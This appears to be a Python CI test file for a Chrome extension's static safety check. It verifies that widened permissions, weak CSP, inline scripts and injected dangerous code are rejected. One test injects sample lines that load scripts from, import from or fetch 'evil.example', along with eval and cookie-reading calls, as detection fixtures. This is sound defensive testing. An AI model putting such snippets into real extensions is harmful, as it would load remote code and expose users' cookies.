"""CI guard for the "Save to Reckon" Chrome extension (extension/).

Runs the static safety check (permissions, forbidden APIs, CSP, locales) and, when node is installed, the JavaScript
unit tests. Also proves the check really fails when someone widens the extension.
"""
import json
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

REPO = Path(__file__).resolve().parent.parent
EXT = REPO / "extension"
CHECK = Path("tools") / "static_check.py"


def run_check(root: Path):
    return subprocess.run([sys.executable, "-I", str(root / CHECK)], capture_output=True, text=True, timeout=60)


class ExtensionStaticTests(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="ext-static-"))
        self.root = self.tmp / "extension"
        shutil.copytree(EXT, self.root, ignore=shutil.ignore_patterns("node_modules", "__pycache__"))

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def edit_manifest(self, fn):
        path = self.root / "manifest.json"
        data = json.loads(path.read_text(encoding="utf-8"))
        fn(data)
        path.write_text(json.dumps(data), encoding="utf-8")

    def assert_fails(self, needle):
        r = run_check(self.root)
        self.assertNotEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn(needle, r.stdout)

    def test_extension_passes_the_static_check(self):
        r = run_check(EXT)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_widened_permissions_fail(self):
        for perm in ("tabs", "cookies", "webRequest", "sidePanel", "history"):
            with self.subTest(perm=perm):
                self.setUp()
                self.edit_manifest(lambda m, p=perm: m["permissions"].append(p))
                self.assert_fails("permissions widened")

    def test_host_access_fails(self):
        self.edit_manifest(lambda m: m.update(host_permissions=["https://*/*"]))
        self.assert_fails("host_permissions")

    def test_all_urls_fails(self):
        self.edit_manifest(lambda m: m.update(optional_host_permissions=["<all_urls>"]))
        self.assert_fails("optional_host_permissions widened")

    def test_content_script_and_external_connect_fail(self):
        self.edit_manifest(lambda m: m.update(content_scripts=[{"matches": ["https://www.google.com/maps/*"], "js": ["src/api.js"]}]))
        self.assert_fails("content_scripts")
        self.setUp()
        self.edit_manifest(lambda m: m.update(externally_connectable={"matches": ["https://*/*"]}))
        self.assert_fails("externally_connectable")

    def test_weak_csp_fails(self):
        self.edit_manifest(lambda m: m.update(content_security_policy={"extension_pages": "script-src 'self' 'unsafe-eval'; object-src 'none'"}))
        self.assert_fails("unsafe-eval")
        self.setUp()
        self.edit_manifest(lambda m: m.update(content_security_policy={"extension_pages": "script-src 'self' https://cdn.example.com; object-src 'none'"}))
        self.assert_fails("remote sources")

    def inject(self, rel, text):
        path = self.root / rel
        path.write_text(path.read_text(encoding="utf-8") + "\n" + text + "\n", encoding="utf-8")

    def test_dangerous_code_fails(self):
        cases = {
            "document.body.innerHTML = x;": "innerHTML",
            "eval('1');": "eval()",
            "const f = new Function('return 1');": "new Function",
            "setTimeout('go()', 10);": "string timer",
            "importScripts('https://evil.example/x.js');": "importScripts",
            "await import('https://evil.example/x.js');": "dynamic import",
            "chrome.tabs.create({url: 'https://www.google.com/maps'});": "tab creation or navigation",
            "window.scrollBy(0, 500);": "scrolling",
            "chrome.cookies.getAll({});": "chrome API outside the allowed permissions",
            "const x = fetch('https://evil.example');": "fetch() outside api.js",
        }
        for code, label in cases.items():
            with self.subTest(code=code):
                self.setUp()
                self.inject("popup/popup.js", code)
                self.assert_fails(label)

    def test_page_reader_must_stay_small_and_blocked_on_google(self):
        self.inject("src/page_reader.js", "export function more() { document.querySelector('a').click(); }")
        self.assert_fails("click(")

    def test_html_rules(self):
        path = self.root / "popup" / "popup.html"
        path.write_text(path.read_text(encoding="utf-8").replace("</body>", "<script>alert(1)</script><button onclick=\"x()\">x</button></body>"), encoding="utf-8")
        self.assert_fails("inline script")
        r = run_check(self.root)
        self.assertIn("inline event handler", r.stdout)

    def test_locales_must_match(self):
        path = self.root / "_locales" / "bn" / "messages.json"
        data = json.loads(path.read_text(encoding="utf-8"))
        data.pop("saveButton")
        path.write_text(json.dumps(data, ensure_ascii=False), encoding="utf-8")
        self.assert_fails("locale keys differ")

    def test_missing_message_key_fails(self):
        path = self.root / "popup" / "popup.html"
        path.write_text(path.read_text(encoding="utf-8").replace('data-i18n="signOut"', 'data-i18n="doesNotExist"'), encoding="utf-8")
        self.assert_fails("doesNotExist")


@unittest.skipUnless(shutil.which("node"), "node is not installed; the JavaScript unit tests are skipped")
class ExtensionJavaScriptTests(unittest.TestCase):
    def test_node_unit_tests_pass(self):
        files = sorted(str(p) for p in (EXT / "tests").glob("*.test.js"))
        self.assertTrue(files)
        r = subprocess.run(["node", "--test", *files], capture_output=True, text=True, timeout=120, cwd=EXT)
        self.assertEqual(r.returncode, 0, r.stdout[-3000:] + r.stderr[-2000:])


if __name__ == "__main__":
    unittest.main()
